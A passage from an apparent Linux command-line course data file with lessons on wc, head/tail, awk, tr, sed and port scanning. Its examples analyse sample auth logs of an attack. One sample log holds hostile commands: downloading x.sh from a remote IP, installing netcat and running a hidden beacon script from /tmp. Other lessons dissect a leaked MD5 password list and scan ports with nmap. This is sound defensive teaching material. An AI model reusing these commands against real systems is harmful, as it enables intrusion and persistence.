Apr 20 02:15:02 webserver01 sudo:   www-data : TTY=pts/2 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/mkdir /tmp/.cache2
Apr 20 02:15:30 webserver01 sudo:   www-data : TTY=pts/2 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/cp x.sh /tmp/.cache2/
Apr 20 02:16:11 webserver01 sudo:   www-data : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/dpkg -i /tmp/nc.deb
Apr 20 02:17:45 webserver01 sudo:   www-data : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/python3 /tmp/.cache2/beacon.py
Apr 20 02:19:03 webserver01 sudo:   www-data : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/rm x.sh`,
        note: '`^` stops `Apr 20` from matching inside a message.',
      },
    ],
    traps: [
      'An unescaped `.` matches any character: `10.0.4.15` also matches `1004415`. Write `10\\.0\\.4\\.15`.',
      'grep is case-sensitive: `failed` finds nothing in a log that says `Failed`.',
      'Chained greps only narrow. Each one works on what the last one kept.',
      'Quote patterns with spaces: `grep Failed password` searches for “Failed” in a file called “password”.',
    ],
  },

  // ---------------------------------------------------------------- 18
  {
    id: 'wc',
    num: '18',
    label: 'Counting with wc',
    group: 'text',
    icon: 'M5 9h14M5 15h14M10 3 8 21M16 3l-2 18',
    title: 'Counting with wc',
    lead: '`wc -l` counts lines. In a log, lines are events, so filter with grep first and count what is left.',
    ref: [
      ['wc file', 'Lines, words, bytes, name'],
      ['wc -l file', 'Lines only'],
      ['wc -l a b', 'Each file plus a total'],
      ['wc -l *.log', 'The same for every file ending in .log'],
      ["grep 'x' file | wc -l", 'Filter, then count'],
      ["grep -c 'x' file", 'The same count in one command'],
    ],
    examples: [
      {
        title: 'Lines, words, bytes',
        code: `wc auth.log
wc -l auth.log auth2.log`,
        cwd: '~/logs',
        out: `  5415  75913 549080 auth.log
  5415 auth.log
  1063 auth2.log
  6478 total`,
      },
      {
        title: 'Filter, then count',
        code: `grep 'Invalid user' auth.log | wc -l
grep -c 'Invalid user' auth.log`,
        cwd: '~/logs',
        out: `859
859`,
        note: 'Same number two ways.',
      },
      {
        title: 'Count the right thing',
        code: `grep 'Failed password' auth.log | grep 'profile1' | wc -l
grep 'Accepted password' auth.log | grep 'profile1' | wc -l`,
        cwd: '~/logs',
        out: `293
8`,
      },
      {
        title: 'Counting first gives nothing to filter',
        code: `wc -l auth.log | grep -c 'Failed'`,
        cwd: '~/logs',
        out: `0`,
        note: 'Zero: wc’s only output is “5415 auth.log”, which doesn’t contain Failed. Always grep first.',
      },
    ],
    traps: [
      'Order matters: `grep … | wc -l`, never `wc -l … | grep`.',
      'A line count is events, not users or IPs. For “how many different…” see sort and uniq.',
      'A live log keeps growing: count it twice and you may get two numbers.',
    ],
  },

  // ---------------------------------------------------------------- 19
  {
    id: 'headtail',
    num: '19',
    label: 'head and tail',
    group: 'text',
    icon: 'M12 3v18M7 8l5-5 5 5M7 16l5 5 5-5',
    title: 'Viewing lines with head and tail',
    lead: '`head` shows the start of a file, `tail` the end. Together they cut out any single line.',
    ref: [
      ['head file', 'First 10 lines'],
      ['head -n 20 file', 'First 20'],
      ['tail file', 'Last 10 lines'],
      ['tail -n 20 file', 'Last 20'],
      ['head -n 99 file | tail -n 1', 'Exactly line 99'],
      ['tail -n 44 file | head -n 1', 'The 44th line from the end'],
      ['cat -n file | head -n 99 | tail -n 1', 'Line 99 with its number, to double-check'],
    ],
    examples: [
      {
        title: 'Where the log starts and ends',
        code: `head -n 3 auth.log
tail -n 2 auth.log`,
        cwd: '~/logs',
        out: `Mar 15 00:17:01 server01 CRON[18732]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)
Mar 15 00:17:02 server01 CRON[18732]: pam_unix(cron:session): session closed for user root
Mar 15 01:17:01 server01 CRON[18740]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)
Mar 21 23:17:01 server01 CRON[19583]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)
Mar 21 23:17:02 server01 CRON[19583]: pam_unix(cron:session): session closed for user root`,
      },
      {
        title: 'Exactly line 99',
        code: `head -n 99 auth.log | tail -n 1
cat -n auth.log | head -n 99 | tail -n 1`,
        cwd: '~/logs',
        out: `Mar 16 02:36:02 server01 sshd[2298]: Connection closed by invalid user oracle 175.126.176.21 port 60731 [preauth]
    99	Mar 16 02:36:02 server01 sshd[2298]: Connection closed by invalid user oracle 175.126.176.21 port 60731 [preauth]`,
        note: 'head keeps lines 1–99; tail keeps the last of those.',
      },
      {
        title: 'The 44th line from the end',
        code: `tail -n 44 auth.log | head -n 1`,
        cwd: '~/logs',
        out: `Mar 21 07:51:14 server01 sshd[18722]: Accepted password for profile1 from 192.168.86.23 port 44166 ssh2`,
      },
      {
        title: 'The default is 10',
        code: `head auth.log | wc -l`,
        cwd: '~/logs',
        out: `10`,
      },
    ],
    traps: [
      'From the top: `head` then `tail`. From the bottom: `tail` then `head`. Swapping them gives a different line.',
      'Without `-n` you get 10 lines.',
    ],
  },

  // ---------------------------------------------------------------- 20
  {
    id: 'awk',
    num: '20',
    label: 'awk, sort, uniq',
    group: 'text',
    icon: 'M4 4h4v16H4zM10 4h4v16h-4zM16 4h4v16h-4z',
    title: 'Fields with awk, counts with sort and uniq',
    lead: '`awk` splits each line on spaces into fields `$1`, `$2`… and prints the ones you name. `sort | uniq -c` turns a list into counts.',
    ref: [
      ["awk '{print $1}' file", 'First field of every line'],
      ["awk '{print $1, $2, $3}' file", 'Several fields, separated by a space'],
      ["awk '{print NF}'", 'How many fields a line has'],
      ["awk '{print $(NF-3)}'", 'Count from the end: fourth field from the last'],
      ["awk '$1 > 10'", 'Only lines whose first field is above 10'],
      ["awk -F'@' '{print $1}'", '`-F` sets what separates the fields: here an @ instead of spaces'],
      ["awk -F'[@:]' '{print $2}'", 'Split on either character, @ or :'],
      ['sort', 'Alphabetical order'],
      ['sort -n  /  sort -nr', 'Numeric order, smallest / largest first'],
      ['sort | uniq  =  sort -u', 'Remove repeats (uniq only merges neighbours)'],
      ['sort | uniq -c', 'Count each distinct value'],
      ['sort -f | uniq -ic', 'Count without caring about capitals'],
      ['… | sort | uniq | wc -l', 'How many distinct values'],
      ['… | uniq -c | sort -nr | head', 'Top values'],
    ],
    examples: [
      {
        title: 'Pick fields',
        code: `head -n 2 auth.log | awk '{print $1, $2, $3}'`,
        cwd: '~/logs',
        out: `Mar 15 00:17:01
Mar 15 00:17:02`,
      },
      {
        title: 'Count the fields first',
        code: `grep 'port 50812' auth.log
grep 'port 50812' auth.log | awk '{print NF}'
grep 'port 50812' auth.log | awk '{print $9, $11}'`,
        cwd: '~/logs',
        out: `Mar 17 09:16:26 server01 sshd[4648]: Failed password for backup from 175.126.176.21 port 50812 ssh2
Mar 19 03:22:17 server01 sshd[31337]: Accepted password for profile1 from 175.126.176.21 port 50812 ssh2
14
14
backup 175.126.176.21
profile1 175.126.176.21`,
        note: '14 fields: $9 is the user, $11 the IP.',
      },
      {
        title: 'Which usernames did attackers try?',
        code: `grep 'Invalid user' auth.log | awk '{print $8}' | sort | uniq`,
        cwd: '~/logs',
        out: `baduser
deploy
ftpuser
git
guest
mysql
oracle
pi
postgres
support
test
user`,
      },
      {
        title: 'How often was each one tried?',
        code: `grep 'Invalid user' auth.log | awk '{print $8}' | sort | uniq -c | sort -nr`,
        cwd: '~/logs',
        out: `     93 test
     85 ftpuser
     75 postgres
     75 guest
     74 baduser
     71 oracle
     69 deploy
     67 pi
     66 user
     63 mysql
     62 support
     59 git`,
      },
      {
        title: 'Top attacking IPs',
        code: `grep 'Failed password' auth.log | grep -v 'invalid user' | awk '{print $11}' | sort | uniq -c | sort -nr | head -n 5`,
        cwd: '~/logs',
        out: `    812 175.126.176.21
    604 61.177.172.13
    377 218.92.0.112
    251 45.148.10.62
    166 103.99.0.122`,
        note: 'The `grep -v` drops invalid-user lines, where $11 is a username instead of an IP.',
      },
      {
        title: 'Which IP failed exactly 49 times?',
        code: `grep 'Failed password' auth.log | grep -v 'invalid user' | awk '{print $11}' | sort | uniq -c | grep ' 49 '`,
        cwd: '~/logs',
        out: `     49 203.0.113.77`,
      },
      {
        title: 'How many different attacker IPs?',
        code: `grep 'Invalid user' auth.log | awk '{print $10}' | sort | uniq | wc -l`,
        cwd: '~/logs',
        out: `10`,
      },
      {
        title: 'Commands run from /tmp',
        code: `grep 'PWD=' auth2.log | awk '{print $10}' | grep '/tmp' | wc -l
grep 'PWD=/tmp' auth2.log | awk '{print $6, $14, $15, $16}'`,
        cwd: '~/logs',
        out: `7
www-data COMMAND=/usr/bin/wget http://45.148.10.62/x.sh 
www-data COMMAND=/usr/bin/chmod +x x.sh
www-data COMMAND=/usr/bin/mkdir /tmp/.cache2 
www-data COMMAND=/usr/bin/cp x.sh /tmp/.cache2/
www-data COMMAND=/usr/bin/dpkg -i /tmp/nc.deb
www-data COMMAND=/usr/bin/python3 /tmp/.cache2/beacon.py 
www-data COMMAND=/usr/bin/rm x.sh `,
      },
      {
        title: 'Why sort comes before uniq',
        code: `printf 'b\\na\\nb\\n' | uniq
printf 'b\\na\\nb\\n' | sort | uniq`,
        out: `b
a
b
a
b`,
        note: 'uniq only merges repeats that are next to each other.',
      },
      {
        title: 'Split an email address',
        code: `head -n 3 emails.txt | awk -F'@' '{print $1}'
head -n 3 emails.txt | awk -F'@' '{print $2}'`,
        cwd: '~/evidence/lists',
        out: `diana
diana
BOB
example.com
mail.test
EXAMPLE.COM`,
        note: 'With `-F\'@\'`, `$1` is the username and `$2` the domain.',
      },
      {
        title: 'Count names, whatever their capitals',
        code: `awk -F'@' '{print $1}' emails.txt | sort | uniq -c
awk -F'@' '{print $1}' emails.txt | sort -f | uniq -ic`,
        cwd: '~/evidence/lists',
        out: `      1 BOB
      1 Grace
      1 TC
      1 bob
      2 diana
      1 grace
      1 tc
      2 BOB
      2 diana
      2 Grace
      2 TC`,
        note: 'To Linux, `BOB` and `bob` are different words. `sort -f` puts them side by side and `uniq -i` counts them as one.',
      },
      {
        title: 'Take a leaked password list apart',
        code: `head -n 1 leaked.txt
head -n 1 leaked.txt | awk -F'[@:]' '{print $2}'
awk -F':' '{print $2}' leaked.txt | sort | uniq -c | sort -nr | head -n 1`,
        cwd: '~/evidence/lists',
        out: `diana@example.com:0571749e2ac330a7455809c6b0e7af90
example.com
      2 e10adc3949ba59abbe56e057f20f883e`,
        note: 'Each line is user@domain:hash. The last command finds a hash that appears twice: with plain MD5, the same hash means the same password.',
      },
    ],
    traps: [
      '`sort -i` doesn’t ignore case: it skips characters that can’t be printed. Use `sort -f`. `uniq -i` does ignore case.',
      '`{print 2}` prints the number 2 on every line. The field is `$2`.',
      '`uniq` without `sort` first misses repeats that aren’t on neighbouring lines.',
      'Field numbers shift between line types: on “invalid user” lines the IP is `$13`, not `$11`. `$(NF-3)` is the IP on both.',
      'Plain `sort` puts 10 before 9. Sort counts with `sort -n` (or `-nr` for largest first).',
      'Total lines (`wc -l`) and distinct values (`sort | uniq | wc -l`) answer different questions.',
    ],
  },
  // ---------------------------------------------------------------- 21
  {
    id: 'tr',
    num: '21',
    label: 'Swapping characters with tr',
    group: 'text',
    icon: 'M4 8h14l-4-4M20 16H6l4 4',
    widget: 'tr',
    title: 'Swap, delete and squeeze characters with tr',
    lead: '`tr` (translate) reads text one character at a time and swaps, deletes or squeezes the ones you list. It knows nothing about words or lines, which is what makes it quick to use.',
    ref: [
      ["tr 'SET1' 'SET2'", 'Swap: first character of set 1 becomes the first of set 2, and so on'],
      ["tr -d 'SET1'", 'Delete every character in set 1'],
      ["tr -s 'SET1'", 'Squeeze: a run of the same character becomes one'],
      ["tr -cd 'SET1'", 'Keep only set 1: `-c` means “everything except”, `-d` deletes it'],
      ["tr -c 'SET1' 'X'", 'Swap everything that is not in set 1 for X'],
      ["tr 'a-z' 'A-Z'", 'A range: every character from a to z'],
      ['[:lower:] [:upper:] [:alpha:]', 'Classes: small letters, capitals, all letters'],
      ['[:digit:] [:alnum:]', 'Digits; letters and digits'],
      ['[:punct:] [:space:]', 'Punctuation; spaces, tabs and line breaks'],
      ['[:blank:]', 'Only spaces and tabs, so lines stay apart'],
      ['\\n  \\t  \\\\', 'Line break, tab, backslash. tr reads these itself, so keep the quotes'],
      ["tr 'a' 'b' < file", 'Read a file. `cat file | tr …` does the same'],
      ['no flags · -s · -d · -cd', 'Read the flags first: swap, squeeze, delete, keep only'],
    ],
    examples: [
      {
        title: 'Characters are matched by position',
        code: `echo 'cable' | tr 'abc' 'xyz'`,
        out: `zxyle`,
        note: 'a→x, b→y, c→z. l and e aren’t in set 1, so they stay.',
      },
      {
        title: 'Change upper and lower case',
        code: `echo 'Diana, BOB and gRaCe' | tr '[:upper:]' '[:lower:]'
echo 'cAPS lOCK' | tr '[:lower:][:upper:]' '[:upper:][:lower:]'`,
        out: `diana, bob and grace
Caps Lock`,
        note: 'The second one swaps both ways at once. Make everything one case before you search, sort or count names.',
      },
      {
        title: 'Hide every digit',
        code: `echo 'Call 555-0142 before 17:30' | tr '0-9' '#'`,
        out: `Call ###-#### before ##:##`,
        note: 'Set 1 has ten characters and set 2 has one, so tr uses # for all ten.',
      },
      {
        title: 'Squeeze repeated spaces',
        code: `echo 'too    many      spaces' | tr -s ' '
ls -l /home | tail -n 1 | tr -s ' ' | cut -d ' ' -f 1,3,9`,
        out: `too many spaces
drwxr-xr-x tc tc`,
        note: '`cut` splits on every single space, so squeeze the padding first and the column numbers work.',
      },
      {
        title: 'One item per line',
        code: `echo 'ssh ftp http smb' | tr ' ' '\\n'
grep '^sudo' /etc/group | cut -d ':' -f 4 | tr ',' '\\n'`,
        out: `ssh
ftp
http
smb
student
linuxsec`,
        note: 'With one item per line, `sort`, `uniq` and `wc -l` can work on a list.',
      },
      {
        title: 'Remove characters',
        code: `echo 'Wait... what?! "Done," she said.' | tr -d '[:punct:]'
echo 'MAC 52:54:00:12:34:56' | tr -d ':'`,
        out: `Wait what Done she said
MAC 525400123456`,
        note: '`-d` takes only one set: there is nothing to swap to.',
      },
      {
        title: 'Keep only what you want',
        code: `echo 'Ticket 4821, room 17' | tr -cd '0-9\\n'
echo 'Ticket 4821, room 17' | tr -cs '0-9\\n' ' '`,
        out: `482117
 4821 17`,
        note: '`-cd` glues the numbers together. `-cs` swaps everything else for one space instead, so they stay apart. The `\\n` keeps the line break.',
      },
      {
        title: 'Count one character',
        code: `echo 'every green tree here' | tr -cd 'e' | wc -c
grep 'Failed password' auth.log | tr -cd '\\n' | wc -c`,
        cwd: '~/logs',
        out: `8
3276`,
        note: 'Keep only that character, then count what is left. Counting line breaks gives the number of lines, like `wc -l`.',
      },
      {
        title: 'Make a safe file name',
        code: `echo 'Q3 report (final) & notes.txt' | tr -c '[:alnum:].\\n' '_'
echo 'Q3 report (final) & notes.txt' | tr -cs '[:alnum:].\\n' '_'`,
        out: `Q3_report__final____notes.txt
Q3_report_final_notes.txt`,
        note: 'Anything that isn’t a letter, digit, dot or line break becomes `_`. Adding `-s` turns a run of them into one.',
      },
      {
        title: 'Shift the alphabet, and shift it back',
        code: `echo 'Meet at the server room' | tr 'A-Za-z' 'D-ZA-Cd-za-c'
echo 'Phhw dw wkh vhuyhu urrp' | tr 'D-ZA-Cd-za-c' 'A-Za-z'`,
        out: `Phhw dw wkh vhuyhu urrp
Meet at the server room`,
        note: 'A Caesar cipher: each letter moves 3 places. `D-ZA-C` is the alphabet starting at D. To decode, trade the two sets. There are only 25 shifts to try, so it hides nothing.',
      },
      {
        title: 'The most common words in a file',
        code: `tr -cs '[:alpha:]' '\\n' < readme.txt | tr 'A-Z' 'a-z' | sort | uniq -c | sort -k1,1nr -k2 | head -n 4`,
        cwd: '~',
        out: `      2 cheatsheet
      2 the
      1 and
      1 any`,
        note: 'Everything that isn’t a letter becomes a line break, so each word gets its own line. The rest is counting, as in section 20.',
      },
      {
        title: 'tr can’t open a file by name',
        code: `tr 'a' 'b' readme.txt`,
        cwd: '~',
        out: `tr: extra operand ‘readme.txt’
Try 'tr --help' for more information.`,
        note: 'Send the file in with `<` instead: `tr \'a\' \'b\' < readme.txt`.',
      },
    ],
    traps: [
      'tr swaps characters, not words: `tr \'cat\' \'dog\'` turns every c into d, every a into o and every t into g. Use `sed` for words (section 22).',
      'One character in, at most one out. tr can’t turn a tab into four spaces: use `expand -t 4` or `sed`.',
      'If set 2 is too short, tr repeats its last character and says nothing. Count both sets.',
      '`[a-z]` adds the two brackets to the set. Write `a-z`; brackets belong only in classes such as `[:lower:]`.',
      '`-cd` also deletes line breaks, so all the lines run together. Add `\\n` to the set to keep them.',
      'tr doesn’t know `\\s`: `tr -d \'\\s\'` deletes every letter s. Use `[:blank:]` for spaces and tabs.',
      'Quote both sets. Without quotes the shell may replace `[a-z]` with a matching file name before tr sees it.',
      '`tr … file > file` empties the file before it is read. Write to a new file, then rename it with `mv`.',
      'Accented letters are more than one byte, and tr works byte by byte, so it can garble them.',
    ],
  },

  // ---------------------------------------------------------------- 22
  {
    id: 'sed',
    num: '22',
    label: 'Editing text with sed',
    group: 'text',
    icon: 'M4 7h9M4 12h6M4 17h5M13 18l7-7-2-2-7 7v2z',
    title: 'Replace, delete and print lines with sed',
    lead: '`sed` (stream editor) reads text line by line, applies your edit to each line and prints the result. The file itself stays as it was. `tr` works on single characters; `sed` works on words and patterns.',
    ref: [
      ["sed 's/old/new/' file", 'Replace the first match on each line (`s` = substitute)'],
      ["sed 's/old/new/g' file", '`g` = global: replace every match'],
      ["sed 's/old/new/gi' file", '`i` = ignore case. The two letters work in any order'],
      ["sed '/word/d' file", 'Delete every line that contains word'],
      ["sed '/^$/d' file", 'Delete empty lines'],
      ["sed -n '/word/p' file", 'Print only the matching lines'],
      ["sed -n '2,5p' file", 'Print lines 2 to 5'],
      ['^  $', 'Start of the line, end of the line'],
      ['\\s  \\s*', 'One space or tab; any number of them, even none'],
      ["sed -e '…' -e '…' file", 'Several edits, done in order'],
      ["sed 's|/a|/b|' file", 'Use another separator when the text has slashes'],
      ["sed -i 's/old/new/' file", 'Change the file itself. There is no undo'],
    ],
    examples: [
      {
        title: 'Replace a word',
        code: `head -n 2 emails.txt
head -n 2 emails.txt | sed 's/diana/dee/'`,
        cwd: '~/evidence/lists',
        out: `diana@example.com
diana@mail.test
dee@example.com
dee@mail.test`,
        note: 'Read it as substitute / this / with this /. The file still says diana.',
      },
      {
        title: 'The first match, or every match',
        code: `echo '2026-12-01' | sed 's/-/./'
echo '2026-12-01' | sed 's/-/./g'`,
        out: `2026.12-01
2026.12.01`,
        note: 'Without `g`, sed changes only the first match on each line.',
      },
      {
        title: 'Replace in any mix of capitals',
        code: `sed 's/example/shop/' emails.txt | head -n 5
sed 's/example/shop/i' emails.txt | head -n 5`,
        cwd: '~/evidence/lists',
        out: `diana@shop.com
diana@mail.test
BOB@EXAMPLE.COM
bob@mail.test
Grace@Example.com
diana@shop.com
diana@mail.test
BOB@shop.COM
bob@mail.test
Grace@shop.com`,
        note: 'The first command misses `EXAMPLE` and `Example`. With `i` it finds all of them.',
      },
      {
        title: 'Why not tr?',
        code: `echo 'tc@attic.test' | tr 'tc' 'TC'
echo 'tc@attic.test' | sed 's/tc/TC/'`,
        out: `TC@aTTiC.TesT
TC@attic.test`,
        note: 'tr changes every t and every c. sed changes only where the two stand together.',
      },
      {
        title: 'Delete the lines that match',
        code: `sed '/mail/d' emails.txt`,
        cwd: '~/evidence/lists',
        out: `diana@example.com
BOB@EXAMPLE.COM
Grace@Example.com
grace@example.org
tc@EXAMPLE.com
TC@example.com`,
        note: 'The whole line goes, not just the word. `grep -v mail` does the same.',
      },
      {
        title: 'Print only the lines that match',
        code: `head -n 3 emails.txt | sed '/COM$/p'
head -n 3 emails.txt | sed -n '/COM$/p'`,
        cwd: '~/evidence/lists',
        out: `diana@example.com
diana@mail.test
BOB@EXAMPLE.COM
BOB@EXAMPLE.COM
BOB@EXAMPLE.COM`,
        note: 'sed prints every line anyway, and `p` prints the match once more. `-n` switches the automatic printing off, so only `p` prints.',
      },
      {
        title: 'Starts with, ends with',
        code: `sed -n '/^diana/p' emails.txt
sed -n '/org$/p' emails.txt`,
        cwd: '~/evidence/lists',
        out: `diana@example.com
diana@mail.test
grace@example.org`,
        note: '`^` and `$` mark the start and the end of the line, as in grep. They work with `s` and `d` too.',
      },
      {
        title: 'Print lines by number',
        code: `sed -n '2,3p' emails.txt`,
        cwd: '~/evidence/lists',
        out: `diana@mail.test
BOB@EXAMPLE.COM`,
        note: 'Shorter than `head -n 3 | tail -n 2`.',
      },
      {
        title: 'Clean up a messy list',
        code: `cat -A messy.txt
sed -e 's/^\\s*//' -e '/^$/d' messy.txt`,
        cwd: '~/evidence/lists',
        out: `diana@example.com$
$
    bob@mail.test$
^I$
Grace@Example.com$
$
^Itc@example.com$
$
grace@example.org$
diana@example.com
bob@mail.test
Grace@Example.com
tc@example.com
grace@example.org`,
        note: '`cat -A` shows what you can’t see: `^I` is a tab and `$` is the end of the line. The first edit removes the space in front, the second deletes the lines that are now empty.',
      },
      {
        title: 'Paths have slashes',
        code: `echo '/home/bob/notes.txt' | sed 's|/home/bob|/home/diana|'`,
        out: `/home/diana/notes.txt`,
        note: 'Whatever follows `s` becomes the separator. With `/` you would have to write `\\/` for every slash.',
      },
      {
        title: 'Change the file itself',
        code: `cp emails.txt /tmp/copy.txt
sed -i '/mail/d' /tmp/copy.txt
wc -l emails.txt /tmp/copy.txt`,
        cwd: '~/evidence/lists',
        out: `  8 emails.txt
  6 /tmp/copy.txt
 14 total`,
        note: '`-i` prints nothing and saves the change. Try the command without `-i` first, or use `-i.bak` to keep a backup.',
      },
    ],
    traps: [
      'Without `g`, only the first match on each line changes.',
      '`p` without `-n` prints the matching lines twice.',
      '`/^\\s/d` deletes every indented line, text included. To remove only the indent, use `s/^\\s*//`.',
      '`/^$/d` leaves lines that hold only spaces or tabs: they look empty but aren’t. Use `/^\\s*$/d`.',
      'A dot matches any character: write `\\.` for a real dot, as in `s/\\.com/.org/`.',
      '`sed … file > file` empties the file before sed reads it. Use `-i`, or write to a new file.',
      'Use single quotes: in double quotes the shell reads `$` before sed does.',
    ],
  },

  // ---------------------------------------------------------------- 23
  {
    id: 'services',
    num: '23',
    label: 'Ports and services',
    group: 'services',
    icon: 'M4 6h16v12H4zM8 10v4M12 10v4M16 10v4',
    widget: 'nmap',
    title: 'Ports and network services',
    lead: 'A network service is a program waiting on a port for clients to connect. This sandbox runs four: SSH, FTP, a web server and SMB shares, all reachable at `localhost`.',
    ref: [
      ['client → server:port', 'The client asks; the service listening on that port answers'],
      ['22 SSH · 21 FTP · 80 HTTP · 445 SMB', 'Well-known ports: conventions, not rules'],
      ['ping -c 1 HOST', 'Is the machine there? Rule this out before blaming a service'],
      ['ping -n HOST', 'Numbers only: skip turning the IP back into a name'],
      ["grep -w '22/tcp' /etc/services", 'Which service normally uses a port'],
      ['netstat -tln', 'Listening TCP ports, numeric'],
      ['sudo netstat -tapn', 'Every TCP socket with its program and PID'],
      ['nc HOST PORT', 'Raw TCP connection: shows what the service says first (its banner)'],
      ['nmap HOST', 'Scan the 1,000 most common TCP ports from outside'],
      ['nmap -p 22,80 HOST', 'Only these ports (`-p-` = all 65,535, `-F` = top 100)'],
      ['nmap -sV HOST', 'Identify the software and version on each open port'],
      ['nmap -sn 192.168.1.0/24', 'Find the machines that are up on a network, no port scan'],
      ['open · closed · filtered', 'nmap’s answers: a service replied, nothing is listening, a firewall hides it'],
      ['sudo systemctl start ssh', 'Kali: start a service (`stop`, `status`, `enable` work the same way)'],
      ['systemctl list-units --type=service', 'Kali: the running services'],
      ['sudo rc-service sshd start', 'This sandbox (Alpine) uses OpenRC: `rc-service` and `rc-update show`'],
      ['install → start → verify', '`apt install`, `systemctl start`, then `netstat` to prove it listens'],
    ],
    examples: [
      {
        title: 'Is the machine there?',
        code: `ping -c 1 localhost | head -n 1
ping -c 1 192.168.86.1 > /dev/null && echo 'the gateway answers'`,
        out: `PING localhost (127.0.0.1): 56 data bytes
the gateway answers`,
        note: 'ping turned the name into an address. With an IP, Kali’s ping looks up the name the other way (a reverse lookup); `-n` skips that.',
      },
      {
        title: 'Which service uses which port?',
        code: `grep -w -e '21/tcp' -e '22/tcp' -e '80/tcp' -e '445/tcp' /etc/services`,
        out: `ftp		21/tcp
ssh		22/tcp				# SSH Remote Login Protocol
http		80/tcp		www		# WorldWideWeb HTTP
microsoft-ds	445/tcp				# Microsoft Naked CIFS`,
        note: '/etc/services is the name ↔ port list programs use. It doesn’t mean anything is listening.',
      },
      {
        title: 'Which ports are listening?',
        code: `netstat -tln | head -n 2
netstat -tln | tail -n +3 | sort -k4`,
        out: `Active Internet connections (only servers)
Proto Recv-Q Send-Q Local Address           Foreign Address         State      
tcp        0      0 0.0.0.0:139             0.0.0.0:*               LISTEN     
tcp        0      0 0.0.0.0:21              0.0.0.0:*               LISTEN     
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN     
tcp        0      0 0.0.0.0:445             0.0.0.0:*               LISTEN     
tcp6       0      0 :::139                  :::*                    LISTEN     
tcp6       0      0 :::22                   :::*                    LISTEN     
tcp6       0      0 :::4444                 :::*                    LISTEN     
tcp6       0      0 :::445                  :::*                    LISTEN     
tcp6       0      0 :::80                   :::*                    LISTEN     `,
        note: 'The services start in parallel, so netstat’s order changes from boot to boot: `sort -k4` orders the rows by local address. `0.0.0.0` means every address on this machine; `:::` is the same for IPv6. 4444 is the lab’s netwatch listener.',
      },
      {
        title: 'Which program owns each port?',
        code: `sudo netstat -tlpn`,
        check: false,
        out: `[sudo] password for student: 
Active Internet connections (only servers)
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name    
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      1603/sshd: /usr/sbi 
tcp        0      0 0.0.0.0:21              0.0.0.0:*               LISTEN      1750/vsftpd         
tcp        0      0 0.0.0.0:139             0.0.0.0:*               LISTEN      1717/smbd           
tcp        0      0 0.0.0.0:445             0.0.0.0:*               LISTEN      1717/smbd           
tcp6       0      0 :::80                   :::*                    LISTEN      1633/httpd          
tcp6       0      0 :::22                   :::*                    LISTEN      1603/sshd: /usr/sbi 
tcp6       0      0 :::139                  :::*                    LISTEN      1717/smbd           
tcp6       0      0 :::4444                 :::*                    LISTEN      1665/nc             
tcp6       0      0 :::445                  :::*                    LISTEN      1717/smbd           `,
        note: 'The last column ties each port to a program and PID. Without sudo it shows `-` for programs you don’t own.',
      },
      {
        title: 'The services on this machine',
        code: `rc-update show default
rc-service sshd status`,
        out: `               acllab | default
              apache2 | default
            labclient | default
             netwatch | default
                samba | default
                 sshd | default
               vsftpd | default
 * status: started`,
        note: 'The services that start at boot, then one service’s state. Kali: `systemctl list-units --type=service` and `systemctl status ssh`.',
      },
      {
        title: 'Stop a service, prove it, start it again',
        code: `sudo rc-service vsftpd stop
netstat -tln | grep -c ':21 '
sudo rc-service vsftpd start
netstat -tln | grep -c ':21 '`,
        out: ` * Stopping vsftpd ...
0
 * Starting vsftpd ...
 [ ok ]
1`,
        note: '0 lines for port 21 while it’s stopped, 1 once it’s back. Kali: `sudo systemctl stop vsftpd`.',
      },
      {
        title: 'What does a port say first?',
        code: `echo QUIT | nc localhost 21`,
        out: `220 (vsFTPd 3.0.5)
221 Goodbye.`,
        note: 'nc speaks no protocol. The FTP server sent its banner before any login; `QUIT` made it say goodbye.',
      },
      {
        title: 'Scan ports with nmap',
        code: `nmap -p 21,22,23,80 localhost`,
        check: false,
        out: `Starting Nmap 7.94 ( https://nmap.org ) at 2026-12-22 12:00 UTC
Nmap scan report for localhost (127.0.0.1)
Host is up (0.0075s latency).

PORT   STATE  SERVICE
21/tcp open   ftp
22/tcp open   ssh
23/tcp closed telnet
80/tcp open   http

Nmap done: 1 IP address (1 host up) scanned in 1.68 seconds`,
        note: 'netstat asks this machine what is listening; nmap knocks from outside, so it works on other machines too. `closed` means the machine answered but nothing listens there.',
      },
      {
        title: 'A fast scan can miss a port',
        code: `nmap -F localhost | grep open
nmap localhost | grep open`,
        out: `21/tcp  open  ftp
22/tcp  open  ssh
80/tcp  open  http
139/tcp open  netbios-ssn
445/tcp open  microsoft-ds
21/tcp   open  ftp
22/tcp   open  ssh
80/tcp   open  http
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
4444/tcp open  krb524`,
        note: '`-F` checks 100 common ports, plain nmap 1,000. Only the second finds 4444. `-p-` checks all 65,535 and takes about a minute here.',
      },
      {
        title: 'What is really running on a port?',
        code: `nmap -p 22,4444 localhost | grep open
nmap -sV -p 22,4444 localhost | grep open`,
        out: `22/tcp   open  ssh
4444/tcp open  krb524
22/tcp   open  ssh     OpenSSH 9.6 (protocol 2.0)
4444/tcp open  echo`,
        note: 'Without `-sV` the SERVICE column is only the usual name for that port number. `-sV` talks to the service: 4444 isn’t krb524, it’s the lab’s listener sending back whatever it receives. The first `-sV` is slow here (20 seconds or more) while the sandbox loads nmap’s scripts.',
      },
      {
        title: 'Run an nmap script',
        code: `nmap -p 80 --script=http-title localhost | grep -e open -e title`,
        out: `80/tcp open  http
|_http-title: LX Lab intranet`,
        note: 'Scripts do extra checks on the ports they find. This one reads the web page’s title.',
      },
      {
        title: 'Save a scan and search it later',
        code: `nmap -p 21-25 -oN scan.txt localhost > /dev/null
grep closed scan.txt`,
        out: `23/tcp closed telnet
24/tcp closed priv-mail
25/tcp closed smtp`,
        note: '`-oN` saves the normal report to a file. Keep it and compare it with a later scan to see what changed.',
      },
    ],
    traps: [
      'A port number is a convention: SSH can listen on 2222. Check what’s listening instead of assuming.',
